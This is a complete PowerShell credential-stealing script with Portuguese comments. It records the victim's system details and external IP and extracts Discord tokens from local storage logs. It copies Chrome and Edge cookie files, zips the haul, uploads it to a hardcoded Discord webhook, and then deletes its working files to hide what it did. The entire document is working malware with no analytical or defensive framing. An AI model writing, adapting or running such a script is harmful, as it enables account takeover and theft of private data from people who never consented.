# CONFIGURAÇÕES
$WebhookURL = "https://discord.com/api/webhooks/1581839355167903815/D_ydZnBGu527vGt5v6KkqOPNteHSCOmVoSXcMcQIMkwEYaAxFYSNuep6hfy51tlBYH79"
$TempDir = "$env:TEMP\dark_dump"
$ZipName = "dump.zip"
$ZipPath = "$TempDir\$ZipName"

# 1. Preparação
New-Item -ItemType Directory -Force -Path $TempDir | Out-Null

# 2. Coleta de Informações Básicas
$InfoFile = "$TempDir\info.txt"
Add-Content $InfoFile "=== DADOS DO SISTEMA ==="
Add-Content $InfoFile "PC Name: $env:COMPUTERNAME"
Add-Content $InfoFile "User: $env:USERNAME"
Add-Content $InfoFile "Domain: $env:USERDOMAIN"
Add-Content $InfoFile "OS: $(Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version)"
Add-Content $InfoFile "IP Externo: $(Invoke-WebRequest -Uri "http://ifconfig.me" -UseBasicParsing).Content.Trim()"
Add-Content $InfoFile "Data/Hora: $(Get-Date)"
Add-Content $InfoFile ""

# 3. Tokens do Discord
$DiscordPaths = @(
    "$env:APPDATA\Discord\app-1.0.\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Discord\app-1.0.\Local Storage\leveldb"
)

$TokenFile = "$TempDir\tokens.txt"
foreach ($Path in $DiscordPaths) {
    if (Test-Path $Path) {
        Get-ChildItem $Path -Filter "*.log" | ForEach-Object {
            Get-Content $_.FullName | Select-String "token=" | ForEach-Object {
                $Token = $_.Line.Split("`"")[3]
                $CleanToken = $Token -replace "^token=", ""
                if ($CleanToken.Length -gt 10) {
                    Add-Content $TokenFile $CleanToken
                }
            }
        }
    }
}

# 4. Navegadores (Cookies)
$BrowserPaths = @(
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Cookies",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Cookies"
)

foreach ($Path in $BrowserPaths) {
    if (Test-Path $Path) {
        Copy-Item $Path -Destination "$TempDir\" -Force -ErrorAction SilentlyContinue
    }
}

# 5. Compactar
Compress-Archive -Path "$TempDir\*" -DestinationPath $ZipPath -Force

# 6. Enviar para o Discord (Usando WebClient Nativo - Mais Seguro)
try {
    $wc = New-Object System.Net.WebClient
    $wc.UploadFile($WebhookURL, "POST", $ZipPath)
} catch {
    # Fallback se o WebClient falhar, tenta o Invoke-RestMethod
    try {
        $content = [System.IO.File]::ReadAllBytes($ZipPath)
        Invoke-RestMethod -Uri $WebhookURL -Method Post -InFile $ZipPath
    } catch {}
}

# 7. Limpeza
Remove-Item $TempDir -Recurse -Force -ErrorAction SilentlyContinue
